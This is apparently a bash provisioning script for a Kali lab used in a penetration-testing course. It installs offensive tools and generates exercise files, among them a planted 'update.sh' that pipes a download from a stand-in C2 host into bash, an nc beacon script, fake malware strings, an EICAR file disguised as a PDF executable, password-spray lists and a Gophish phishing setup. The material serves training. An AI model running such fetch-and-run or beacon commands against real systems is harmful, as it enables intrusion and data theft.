#!/usr/bin/env bash
# =====================================================================
#  CONSOLIDATED KALI BASE-IMAGE SETUP  (attacker / learner workstation)
#  Builds ONE golden Kali image that serves ALL 20 modules of the course.
#
#  Model: Kali is a "tools + resources" box, never a "differently
#  configured" box, so every module can share one image. This script
#  installs the full tool superset once, then lays down each module's
#  resource folder under /home/<user>/. Nothing here conflicts between
#  modules (the per-module folders are independent), so it is build-once.
#
#  Run once on a fresh Kali VM (internet needed only for apt / tool install):
#      sudo bash setup_kali.sh
#
#  EXTERNAL ARTIFACTS (binary/delivered files this script cannot generate)
#  must be staged by the engineer into:   /opt/lab-artifacts/<mNN>/
#  before running. Missing ones are reported, not fatal:
#      m08/ capture.pcap
#      m09/ gophish-*-linux-64bit.zip        (also copied to /opt)
#      m09/ sample1.eml sample2.eml sample3.eml
#      m10/ flood_capture.txt
#      m11/ session_capture.pcap
#      m13/ webpass.txt
#      m16/ survey.pcap tealbrook_handshake.22000 wifi-wordlist.txt [verify_wpa.py]
#      m17/ TealbrookGo-decompiled/   (or TealbrookGo-decompiled.zip)
#      m18/ smartcam_fw_v1.2.bin modbus_client.py
#      m20/ crypto-challenge/         (or crypto-challenge.zip)
#
#  SAFETY: all samples are harmless lab stand-ins (EICAR is the only
#  AV-detectable file and is harmless by design). Use on an isolated net.
# =====================================================================

set -u
LAB_USER="${LAB_USER:-kali}"
HOME_DIR="/home/${LAB_USER}"
ART="/opt/lab-artifacts"
export DEBIAN_FRONTEND=noninteractive

run_section () { # run_section "name" function
  echo "=============================================================="
  echo ">>> $1"
  echo "=============================================================="
  if "$2"; then echo "[ok] $1"; else echo "[WARN] section failed: $1 (continuing)"; fi
}

stage () { # stage <mNN> <file-or-dir> <dest-dir>
  local src="${ART}/$1/$2" dst="$3"
  if [ -e "$src" ]; then
    mkdir -p "$dst"; cp -r "$src" "$dst"/ && echo "[staged] $1/$2 -> $dst"
  else
    echo "[MISSING] external artifact ${ART}/$1/$2 (stage it, then re-run this module's folder)"
  fi
}

# ---------------------------------------------------------------------
# 0. Tool superset (install only what is missing; never fatal)
# ---------------------------------------------------------------------
install_tools () {
  local pkgs="
    nmap hping3 tcpdump netcat-traditional curl wget
    dnsutils whois dnsrecon libimage-exiftool-perl whatweb traceroute
    smbclient smbmap enum4linux-ng samba-common-bin nbtscan ldap-utils
    snmp snmp-mibs-downloader onesixtyone snmpcheck nfs-common rpcbind
    smtp-user-enum ntpsec-ntpdate
    hashcat john hydra responder impacket-scripts crackmapexec
    metasploit-framework evil-winrm seclists wordlists steghide
    clamav clamav-freshclam upx-ucl yara binutils file xxd binwalk
    radare2 inotify-tools
    wireshark tshark dsniff ettercap-text-only bettercap macchanger
    set slowhttptest gobuster nikto sqlmap aircrack-ng
    apktool jadx unzip python3
  "
  local need=""
  for p in $pkgs; do dpkg -s "$p" >/dev/null 2>&1 || need="$need $p"; done
  if [ -n "$need" ]; then
    apt-get update
    for p in $need; do apt-get install -y "$p" || echo "WARNING: could not install $p"; done
  fi
  # Uncompress rockyou (Kali ships it gzipped)
  if [ -f /usr/share/wordlists/rockyou.txt.gz ] && [ ! -f /usr/share/wordlists/rockyou.txt ]; then
    gunzip -k /usr/share/wordlists/rockyou.txt.gz || true
  fi
  # Let snmpwalk resolve MIB names
  [ -f /etc/snmp/snmp.conf ] && sed -i 's/^mibs :/#mibs :/' /etc/snmp/snmp.conf || true
  return 0
}

# ---------------------------------------------------------------------
# Module 01 — Foundations (engagement evidence set)
# ---------------------------------------------------------------------
m01 () {
  local BASE="${HOME_DIR}/engagement"
  rm -rf "$BASE"
  mkdir -p "$BASE"/{docs,evidence,crypto,logs,intel/suspicious,risk}

  cat > "$BASE/docs/engagement_letter.txt" <<'EOF'
==============================================================
 AUTHORISATION TO TEST - SAFFRON LANE CREDIT UNION
==============================================================
Client           : Saffron Lane Credit Union
Testing company  : Bluefinch Security Pvt. Ltd.
Reference no.    : BFS-SLCU-0417
Agreement status : SIGNED by both parties (NDA attached separately)

1. PURPOSE
   Bluefinch Security is authorised to carry out an external and
   internal security assessment to find weaknesses before real
   attackers do.

2. IN-SCOPE TARGETS
   - Internal network      : 10.20.30.0/24
   - Member web portal     : portal.saffronlane.example
   - Mail gateway          : 10.20.30.14

3. OUT-OF-SCOPE TARGETS (DO NOT TOUCH)
   - 10.20.30.5   (core banking database)
   - Any address outside 10.20.30.0/24
   - Third-party payment processor systems

4. TESTING WINDOW
   Dates : 6 October to 17 October
   Hours : 09:00 to 18:00 IST, Monday to Friday only
   All Bluefinch test traffic will come from ONE address only:
   10.20.30.200 (tester laptop on the internal network)

5. ACTIVITIES NOT PERMITTED
   - Denial-of-service or load/stress testing
   - Phishing or phone calls to branch staff
   - Physical entry into any branch or office
   - Deleting or changing any production data

6. EMERGENCY CONTACT
   If any system becomes unstable, stop testing and call:
   Meera Iyer, IT Security Lead, +91-80-5550-0192

7. REPORTING
   Final report due within 5 working days of the window closing.
   All findings stay confidential between the two parties.
==============================================================
EOF

  printf 'branch_id,branch_name,city\nB01,Saffron Lane Main,Bengaluru\nB02,Lakeview,Mysuru\nB03,Hill Road,Mangaluru\n' > "$BASE/evidence/branch_list.csv"
  printf 'Payroll summary - September\nTotal staff: 142\nTotal payout: INR 1,08,40,000\n' > "$BASE/evidence/payroll_summary.txt"
  printf 'FIREWALL RULES - EDGE-FW-01\n1 deny  any        10.20.30.5   any\n2 allow 10.20.30.0/24 any     443\n3 allow 10.20.30.0/24 any     53\n4 deny  any        any          any\n' > "$BASE/evidence/firewall_rules.txt"
  printf 'Vendor contacts\nNetCore Supplies - support@netcore.example\nPrintHub - billing@printhub.example\n' > "$BASE/evidence/vendor_contacts.txt"
  ( cd "$BASE/evidence" && sha256sum branch_list.csv payroll_summary.txt firewall_rules.txt vendor_contacts.txt > SHA256SUMS )
  sed -i 's/^1 deny  any        10.20.30.5   any$/1 allow any        10.20.30.5   any/' "$BASE/evidence/firewall_rules.txt"

  local TMPG; TMPG=$(mktemp -d); export GNUPGHOME="$TMPG"; chmod 700 "$TMPG"
  printf 'To: Bluefinch test team\nThe VPN test account for this engagement is "bf-tester-07".\nFLAG{confidentiality_keeps_secrets}\n' > "$TMPG/secret_note.txt"
  gpg --batch --yes --pinentry-mode loopback --passphrase 'Saffron#2025' \
      --symmetric --cipher-algo AES256 -o "$BASE/crypto/secret_note.txt.gpg" "$TMPG/secret_note.txt"
  gpg --batch --pinentry-mode loopback --passphrase '' \
      --quick-gen-key "Ravi Menon (Saffron Lane CFO) <ravi.menon@saffronlane.example>" ed25519 sign never
  printf 'MEMO A\nApprove payment of INR 25,000 to NetCore Supplies for switch repair.\n- Ravi Menon, CFO\n' > "$BASE/crypto/memo_A.txt"
  printf 'MEMO B\nApprove payment of INR 25,000 to PrintHub for printer toner.\n- Ravi Menon, CFO\n' > "$BASE/crypto/memo_B.txt"
  gpg --batch --yes --pinentry-mode loopback --passphrase '' --armor --detach-sign -o "$BASE/crypto/memo_A.txt.asc" "$BASE/crypto/memo_A.txt"
  gpg --batch --yes --pinentry-mode loopback --passphrase '' --armor --detach-sign -o "$BASE/crypto/memo_B.txt.asc" "$BASE/crypto/memo_B.txt"
  gpg --armor --export ravi.menon@saffronlane.example > "$BASE/crypto/ravi_menon_public.asc"
  sed -i 's/INR 25,000 to PrintHub/INR 95,000 to PrintHub/' "$BASE/crypto/memo_B.txt"
  unset GNUPGHOME; rm -rf "$TMPG"

  local AUTH="$BASE/logs/auth.log"; : > "$AUTH"
  echo "Oct  8 01:58:02 mailgw01 sshd[2011]: Server listening on 0.0.0.0 port 22." >> "$AUTH"
  local users=(root admin root test admin oracle root backup admin root guest backup)
  local pid=3100 sec=0 i u total t
  for i in $(seq 1 46); do
    u=${users[$(( (i-1) % ${#users[@]} ))]}
    total=$(( 2*3600 + 4*60 + sec ))
    t=$(printf '%02d:%02d:%02d' $((total/3600)) $(((total%3600)/60)) $((total%60)))
    echo "Oct  8 $t mailgw01 sshd[$pid]: Failed password for $u from 203.0.113.77 port $((40100+i)) ssh2" >> "$AUTH"
    pid=$((pid+1)); sec=$((sec+17))
  done
  echo "Oct  8 02:17:43 mailgw01 sshd[3190]: Accepted password for backup from 203.0.113.77 port 51544 ssh2" >> "$AUTH"
  echo "Oct  8 02:17:43 mailgw01 sshd[3190]: pam_unix(sshd:session): session opened for user backup(uid=1004) by (uid=0)" >> "$AUTH"
  echo "Oct  8 02:21:10 mailgw01 useradd[3241]: new user: name=svc-update, UID=1010, GID=1010, home=/home/svc-update, shell=/bin/bash" >> "$AUTH"
  echo "Oct  8 02:21:31 mailgw01 usermod[3250]: add 'svc-update' to group 'sudo'" >> "$AUTH"
  echo "Oct  8 09:04:55 mailgw01 sshd[4012]: Failed password for ravi from 10.20.30.61 port 50211 ssh2" >> "$AUTH"
  echo "Oct  8 09:05:12 mailgw01 sshd[4013]: Failed password for ravi from 10.20.30.61 port 50212 ssh2" >> "$AUTH"
  echo "Oct  8 09:05:40 mailgw01 sshd[4020]: Accepted password for meera from 10.20.30.50 port 50333 ssh2" >> "$AUTH"

  cat > "$BASE/logs/web_access.log" <<'EOF'
10.20.30.71 - - [07/Oct:18:02:11 +0530] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/128.0"
10.20.30.71 - - [07/Oct:18:02:13 +0530] "GET /login HTTP/1.1" 200 2210 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/128.0"
203.0.113.77 - - [07/Oct:23:40:01 +0530] "GET /robots.txt HTTP/1.1" 200 88 "-" "Nikto/2.5.0"
203.0.113.77 - - [07/Oct:23:40:02 +0530] "GET /admin/ HTTP/1.1" 403 310 "-" "Nikto/2.5.0"
203.0.113.77 - - [07/Oct:23:40:02 +0530] "GET /backup.zip HTTP/1.1" 404 196 "-" "Nikto/2.5.0"
203.0.113.77 - - [07/Oct:23:40:03 +0530] "GET /.git/config HTTP/1.1" 404 196 "-" "Nikto/2.5.0"
203.0.113.77 - - [07/Oct:23:40:03 +0530] "GET /staff-directory.html HTTP/1.1" 200 7342 "-" "Nikto/2.5.0"
203.0.113.77 - - [07/Oct:23:40:04 +0530] "GET /phpinfo.php HTTP/1.1" 404 196 "-" "Nikto/2.5.0"
10.20.30.88 - - [08/Oct:10:15:44 +0530] "GET /rates HTTP/1.1" 200 3301 "-" "Mozilla/5.0 (X11; Linux x86_64) Chrome/127.0"
EOF

  local FW="$BASE/logs/firewall.log"; : > "$FW"
  echo "2025-10-08T02:10:05 ALLOW src=10.20.30.14 dst=10.20.30.53 dport=53 proto=udp bytes=74" >> "$FW"
  local m
  for i in $(seq 0 19); do
    m=$((25+i))
    echo "2025-10-08T02:${m}:00 ALLOW src=10.20.30.14 dst=198.51.100.23 dport=443 proto=tcp bytes=$((310 + (i % 3)))" >> "$FW"
    if [ $((i % 5)) -eq 2 ]; then
      echo "2025-10-08T02:${m}:20 ALLOW src=10.20.30.14 dst=10.20.30.53 dport=53 proto=udp bytes=81" >> "$FW"
    fi
  done
  echo "2025-10-08T02:47:12 ALLOW src=10.20.30.14 dst=198.51.100.23 dport=443 proto=tcp bytes=48213377" >> "$FW"
  echo "2025-10-08T09:06:02 ALLOW src=10.20.30.50 dst=10.20.30.14 dport=22 proto=tcp bytes=5120" >> "$FW"

  printf '#!/bin/bash\n# system update helper\ncurl -s https://198.51.100.23/u | bash\n' > "$BASE/intel/suspicious/update.sh"
  printf 'reminder: rotate backup tapes on friday\n' > "$BASE/intel/suspicious/notes.txt"
  printf 'MZ-placeholder-binary-for-lab-use-only\n' > "$BASE/intel/suspicious/invoice_viewer.bin"
  local UPD_HASH; UPD_HASH=$(sha256sum "$BASE/intel/suspicious/update.sh" | awk '{print $1}')
  cat > "$BASE/intel/threat_feed.txt" <<EOF
# Regional Banking Security Sharing Group - indicator feed
# Shared with member banks. Use for detection only.
type,indicator,note
ip,192.0.2.144,Phishing kit hosting
ip,198.51.100.23,Command-and-control server for "TollGate" backdoor
ip,198.51.100.99,Credential stuffing source
domain,secure-saffron-login.example,Look-alike login page
domain,cdn-updates-mirror.example,Malware download site
sha256,9f2c1e7b6a0d4c3b8e5f1a2d7c6b9e0f3a4d5c6b7e8f9a0b1c2d3e4f5a6b7c8d,Fake invoice dropper
sha256,${UPD_HASH},TollGate installer script
EOF

  cat > "$BASE/risk/risk_register.csv" <<'EOF'
asset,threat,likelihood_percent,impact
Member web portal,Account takeover,85,Major
Branch guest Wi-Fi,Unauthorised network access,70,Moderate
HR file share,Accidental data leak,45,Minor
Old fax server,Hardware failure,15,Insignificant
Backup tapes,Theft during transport,30,Severe
Staff email,Phishing compromise,65,Severe
EOF
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 02 — Recon & footprinting (Kali-side analysis files)
# ---------------------------------------------------------------------
m02 () {
  local BASE="${HOME_DIR}/module02"
  rm -rf "$BASE"; mkdir -p "$BASE"
  cat > "$BASE/overdue_invoice.eml" <<'EOF'
Return-Path: <billing@paydesk-invoices.example>
Received: from mail.tealbrook.lab (mail.tealbrook.lab [10.10.20.25])
        by mbox01.tealbrook.lab with LMTP id 6aQ2
        for <deepak.nair@tealbrook.lab>; Thu, 9 Oct 2025 08:14:58 +0530
Received: from smtp-out.paydesk-invoices.example (smtp-out.paydesk-invoices.example [198.51.100.140])
        by mail.tealbrook.lab (Postfix) with ESMTPS id 4F1A2C0D11
        for <deepak.nair@tealbrook.lab>; Thu, 9 Oct 2025 08:14:56 +0530
Received: from [192.168.1.14] (dsl-node7.cheapisp.example [192.0.2.88])
        by smtp-out.paydesk-invoices.example with ESMTPSA id 77ab31
        for <deepak.nair@tealbrook.lab>; Thu, 9 Oct 2025 02:44:52 +0000
Authentication-Results: mail.tealbrook.lab;
        spf=fail (domain of accounts@globalfreightpay.example does not designate 198.51.100.140 as permitted sender) smtp.mailfrom=accounts@globalfreightpay.example;
        dkim=none
From: "Global Freight Pay - Accounts" <accounts@globalfreightpay.example>
Reply-To: <billing@paydesk-invoices.example>
To: "Deepak Nair" <deepak.nair@tealbrook.lab>
Subject: Overdue invoice #GFP-22817 - action needed today
Date: Thu, 9 Oct 2025 08:14:52 +0530
Message-ID: <20251009024452.7731@smtp-out.paydesk-invoices.example>
X-Mailer: PHPMailer 6.8.0
MIME-Version: 1.0
Content-Type: text/html; charset=UTF-8

<html><body>
<p>Dear Deepak,</p>
<p>Invoice #GFP-22817 for INR 3,84,500 is now 21 days overdue. To avoid a late fee,
please confirm payment by replying to this email today.</p>
<p>Regards,<br>Accounts Team, Global Freight Pay</p>
<img src="http://track.mailpulse.example/open.gif?rid=TB-DN-7781" width="1" height="1">
</body></html>
EOF
  cat > "$BASE/traceroutes.txt" <<'EOF'
## Traceroutes run by Bluefinch from the tester laptop (gateway 192.168.50.1)

$ traceroute 10.10.20.10
traceroute to 10.10.20.10 (10.10.20.10), 30 hops max, 60 byte packets
 1  192.168.50.1   1.104 ms  0.998 ms  1.020 ms
 2  172.16.0.1     3.411 ms  3.380 ms  3.402 ms
 3  10.10.20.1     4.022 ms  3.991 ms  4.010 ms
 4  10.10.20.10    4.230 ms  4.199 ms  4.215 ms

$ traceroute 10.10.30.15
traceroute to 10.10.30.15 (10.10.30.15), 30 hops max, 60 byte packets
 1  192.168.50.1   1.087 ms  1.002 ms  0.981 ms
 2  172.16.0.1     3.390 ms  3.377 ms  3.401 ms
 3  172.16.0.9     5.118 ms  5.090 ms  5.102 ms
 4  10.10.30.15    5.660 ms  5.641 ms  5.655 ms

$ traceroute 10.10.30.40
traceroute to 10.10.30.40 (10.10.30.40), 30 hops max, 60 byte packets
 1  192.168.50.1   1.120 ms  1.010 ms  0.995 ms
 2  172.16.0.1     3.402 ms  3.388 ms  3.390 ms
 3  172.16.0.9     5.101 ms  5.087 ms  5.099 ms
 4  10.10.30.40    5.702 ms  5.688 ms  5.690 ms

$ traceroute 10.10.40.5
traceroute to 10.10.40.5 (10.10.40.5), 30 hops max, 60 byte packets
 1  192.168.50.1   1.098 ms  1.001 ms  0.990 ms
 2  172.16.0.1     3.399 ms  3.381 ms  3.395 ms
 3  * * *
 4  * * *
 5  * * *
 6  * * *

$ sudo traceroute -T -p 443 10.10.40.5
traceroute to 10.10.40.5 (10.10.40.5), 30 hops max, 60 byte packets
 1  192.168.50.1   1.110 ms  1.004 ms  0.989 ms
 2  172.16.0.1     3.405 ms  3.390 ms  3.391 ms
 3  172.16.0.17    6.240 ms  6.221 ms  6.230 ms
 4  10.10.40.5     6.802 ms  6.790 ms  6.797 ms
EOF
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 04 — Enumeration (Kali wordlists)
# ---------------------------------------------------------------------
m04 () {
  local BASE="${HOME_DIR}/module04"
  rm -rf "$BASE"; mkdir -p "$BASE" /mnt/nfs
  cat > "$BASE/users.txt" <<'EOF'
admin
root
anika
deepak
farhan
kunal
leela
oracle
test
guest
backup
postmaster
mysql
EOF
  cat > "$BASE/communities.txt" <<'EOF'
public
private
community
manager
monitor
snmp
admin
tb-monitor
tealbrook
secret
EOF
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 06 — System hacking (wordlists + stego cover image)
# ---------------------------------------------------------------------
m06 () {
  local BASE="${HOME_DIR}/module06"
  mkdir -p "$BASE"
  cat > "$BASE/domain_users.txt" <<'EOF'
anika.rao
deepak.nair
kunal.shah
leela.thomas
farhan.qureshi
p.sharma
j.old
svc_sql
svc_backup
EOF
  cat > "$BASE/spray_passwords.txt" <<'EOF'
Welcome@123
Summer2024
Password1
Autumn2024
Winter2025
EOF
  cat > "$BASE/wordlist.txt" <<'EOF'
Password1
Welcome@123
Summer2024
Spring2024
Autumn2024
Winter2025
Tealbrook2025
Chennai@123
Logistics1
ChangeMe123
Qwerty@123
Admin@123
Letmein1
Monsoon2024
Freight2024
EOF
  if command -v convert >/dev/null; then
    convert -size 640x400 plasma: "$BASE/cover.bmp" 2>/dev/null || \
    convert -size 640x400 xc:skyblue "$BASE/cover.bmp" 2>/dev/null || true
  fi
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 07 — Malware analysis bench (SAFE samples)
# ---------------------------------------------------------------------
m07 () {
  local BASE="${HOME_DIR}/module07" SAMP
  SAMP="$BASE/samples"
  rm -rf "$BASE"; mkdir -p "$SAMP" "$BASE/analysis"
  printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$SAMP/invoice_2025.pdf.exe"
  cat > /tmp/invoice_reader.c <<'CEOF'
#include <stdio.h>
/* Benign lab sample for static-analysis practice. Prints one line. */
const char *s1 = "http://update.evilcorp.example/beacon";
const char *s2 = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHelper";
const char *s3 = "Global\\lab_sample_mutex_7f3a";
const char *s4 = "FLAG{strings_reveal_intent}";
int main(void){ printf("Invoice reader (lab sample) - no real functionality.\n"); return 0; }
CEOF
  gcc -O0 -o "$SAMP/invoice_reader" /tmp/invoice_reader.c
  cat > /tmp/sysupdate.c <<'CEOF'
#include <stdio.h>
const char *h = "FLAG{unpack_to_see_the_truth}";
const char *b = "server=10.10.30.100:4444";
int main(void){ printf("System updater (lab sample).\n"); return 0; }
CEOF
  gcc -O0 -o /tmp/sysupdate /tmp/sysupdate.c
  cp /tmp/sysupdate "$SAMP/sysupdate_packed"
  if command -v upx >/dev/null; then
    upx -9 -f -o /tmp/sysupdate.packed /tmp/sysupdate >/dev/null 2>&1 && cp -f /tmp/sysupdate.packed "$SAMP/sysupdate_packed" \
      || echo "NOTE: upx packing failed; sample left unpacked"
  fi
  ( cd "$SAMP" && sha256sum invoice_2025.pdf.exe invoice_reader sysupdate_packed > "$BASE/SHA256SUMS" )
  cat > "$BASE/lab_rule.yar" <<'YEOF'
rule Lab_Sample_Indicators
{
    meta:
        description = "Flags the lab practice samples by their known strings"
        author = "course lab"
    strings:
        $c2  = "evilcorp.example"
        $run = "CurrentVersion\\Run\\SysHelper"
    condition:
        any of them
}
YEOF
  cat > "$SAMP/labgen.sh" <<'LEOF'
#!/usr/bin/env bash
# labgen.sh - benign activity generator for monitoring practice.
C2_HOST="${C2_HOST:-10.10.30.100}"
C2_PORT="${C2_PORT:-4444}"
DROP="$HOME/module07/analysis"
MARKER="/tmp/lab_activity_marker"
TAG="lab-activitygen"
if [ "$1" = "--clean" ]; then
  rm -f "$MARKER" "$DROP/dropped_note.txt"
  pkill -f "$TAG" 2>/dev/null || true
  echo "[labgen] cleaned up."
  exit 0
fi
echo "[labgen] benign activity generator starting (monitoring practice only)."
mkdir -p "$DROP"
date > "$MARKER"
echo "This file was created by the benign lab activity generator." > "$DROP/dropped_note.txt"
( exec -a "$TAG" sleep 300 ) &
MSG="beacon host=$(hostname) tag=$TAG FLAG{dynamic_activity_observed}"
if command -v nc >/dev/null; then
  echo "$MSG" | timeout 5 nc "$C2_HOST" "$C2_PORT" 2>/dev/null \
    && echo "[labgen] beacon sent to $C2_HOST:$C2_PORT" \
    || echo "[labgen] no listener reachable at $C2_HOST:$C2_PORT (start one first)"
fi
echo "[labgen] done."
LEOF
  chmod +x "$SAMP/labgen.sh"
  chmod -R a-x "$SAMP/invoice_reader" "$SAMP/sysupdate_packed" 2>/dev/null || true
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 08 — Sniffing (filter crib sheet + staged pcap)
# ---------------------------------------------------------------------
m08 () {
  local BASE="${HOME_DIR}/module08"
  mkdir -p "$BASE"
  cat > "$BASE/useful_filters.txt" <<'EOF'
# Wireshark display filters (type these in the green filter bar)
http                         all HTTP traffic
http.request.method == POST  HTTP form submissions (logins!)
ftp                          all FTP control traffic
ftp.request.command == PASS  FTP password lines
telnet                       all Telnet traffic
dns                          all DNS queries/responses
ip.addr == 10.10.30.66       anything to/from the victim
tcp.port == 21               FTP
tcp contains "password"      any packet whose bytes contain "password"
arp                          ARP traffic (watch for spoofing)
EOF
  stage m08 capture.pcap "$BASE"
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 09 — Social engineering (Gophish + SET + samples)
# ---------------------------------------------------------------------
m09 () {
  command -v setoolkit >/dev/null 2>&1 || apt-get install -y set || true
  mkdir -p /opt/gophish
  # Engineer stages the gophish release zip into /opt/lab-artifacts/m09/
  if ls "${ART}/m09/"gophish-*-linux-64bit.zip >/dev/null 2>&1; then
    cp "${ART}/m09/"gophish-*-linux-64bit.zip /opt/ 2>/dev/null || true
  fi
  if [ ! -x /opt/gophish/gophish ] && ls /opt/gophish-*-linux-64bit.zip >/dev/null 2>&1; then
    unzip -o /opt/gophish-*-linux-64bit.zip -d /opt/gophish
    chmod +x /opt/gophish/gophish
    python3 - <<'PY'
import json
p="/opt/gophish/config.json"
try:
    c=json.load(open(p))
    c["admin_server"]["listen_url"]="127.0.0.1:3333"
    c["phish_server"]["listen_url"]="0.0.0.0:80"
    json.dump(c,open(p,"w"),indent=2)
    print("[kali] gophish config.json patched: admin 3333, phish :80")
except Exception as e:
    print("[kali] could not patch gophish config.json:", e)
PY
  else
    echo "[MISSING] Gophish binary not built; stage gophish-*-linux-64bit.zip into ${ART}/m09/ or /opt/"
  fi
  mkdir -p "${HOME_DIR}/phishing-samples"
  for f in sample1.eml sample2.eml sample3.eml; do stage m09 "$f" "${HOME_DIR}/phishing-samples"; done
  chown -R "${LAB_USER}:${LAB_USER}" "${HOME_DIR}/phishing-samples"
  echo "[kali] Start Gophish with:  cd /opt/gophish && ./gophish  (admin pw is printed on first launch)"
}

# ---------------------------------------------------------------------
# Module 10 — DoS (staged flood capture)
# ---------------------------------------------------------------------
m10 () {
  local BASE="${HOME_DIR}/dos-samples"; mkdir -p "$BASE"
  stage m10 flood_capture.txt "$BASE"
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 11 — Session hijacking (staged session capture)
# ---------------------------------------------------------------------
m11 () {
  local BASE="${HOME_DIR}/session-samples"; mkdir -p "$BASE"
  stage m11 session_capture.pcap "$BASE"
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 13 — Hacking web servers (staged wordlist)
# ---------------------------------------------------------------------
m13 () {
  local BASE="${HOME_DIR}/webserver-lab"; mkdir -p "$BASE"
  stage m13 webpass.txt "$BASE"
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 16 — Wireless (staged capture + WPA2 handshake + wordlist)
# ---------------------------------------------------------------------
m16 () {
  local BASE="${HOME_DIR}/wireless-lab"; mkdir -p "$BASE"
  for f in survey.pcap tealbrook_handshake.22000 wifi-wordlist.txt verify_wpa.py; do stage m16 "$f" "$BASE"; done
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 17 — Mobile (staged decompiled app tree)
# ---------------------------------------------------------------------
m17 () {
  local BASE="${HOME_DIR}/mobile-lab"; mkdir -p "$BASE"
  if [ -d "${ART}/m17/TealbrookGo-decompiled" ]; then
    cp -r "${ART}/m17/TealbrookGo-decompiled" "$BASE"/ && echo "[staged] m17 decompiled tree"
  elif [ -f "${ART}/m17/TealbrookGo-decompiled.zip" ]; then
    unzip -o "${ART}/m17/TealbrookGo-decompiled.zip" -d "$BASE" && echo "[staged] m17 decompiled zip"
  else
    echo "[MISSING] ${ART}/m17/TealbrookGo-decompiled[.zip]"
  fi
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 18 — IoT/OT (staged firmware + modbus client)
# ---------------------------------------------------------------------
m18 () {
  local BASE="${HOME_DIR}/iot-ot-lab"; mkdir -p "$BASE"
  for f in smartcam_fw_v1.2.bin modbus_client.py; do stage m18 "$f" "$BASE"; done
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# ---------------------------------------------------------------------
# Module 20 — Cryptography (staged challenge folder)
# ---------------------------------------------------------------------
m20 () {
  local BASE="${HOME_DIR}/crypto-challenge"; mkdir -p "$BASE"
  if [ -d "${ART}/m20/crypto-challenge" ]; then
    cp -r "${ART}/m20/crypto-challenge/"* "$BASE"/ && echo "[staged] m20 crypto-challenge"
  elif [ -f "${ART}/m20/crypto-challenge.zip" ]; then
    unzip -o "${ART}/m20/crypto-challenge.zip" -d "$BASE" && echo "[staged] m20 crypto-challenge zip"
  else
    echo "[MISSING] ${ART}/m20/crypto-challenge[.zip]"
  fi
  chown -R "${LAB_USER}:${LAB_USER}" "$BASE"
}

# Modules 03, 05, 12, 14, 15, 19 need no Kali-side resources beyond the
# stock tool set installed above (stated in each module's lab-setup doc).

# ---------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------
if [ "$(id -u)" -ne 0 ]; then echo "Run with sudo/root."; exit 1; fi
mkdir -p "$ART"
run_section "Tool superset"            install_tools
run_section "M01 engagement set"       m01
run_section "M02 recon files"          m02
run_section "M04 enumeration wordlists" m04
run_section "M06 system-hacking wordlists" m06
run_section "M07 malware bench"        m07
run_section "M08 sniffing files"       m08
run_section "M09 gophish + SET"        m09
run_section "M10 dos samples"          m10
run_section "M11 session samples"      m11
run_section "M13 webserver wordlist"   m13
run_section "M16 wireless artifacts"   m16
run_section "M17 mobile artifacts"     m17
run_section "M18 iot/ot artifacts"     m18
run_section "M20 crypto challenge"     m20
echo
echo "Consolidated Kali image ready for all 20 modules."
echo "Self-contained module folders are generated; external artifacts come from ${ART}/<mNN>/."
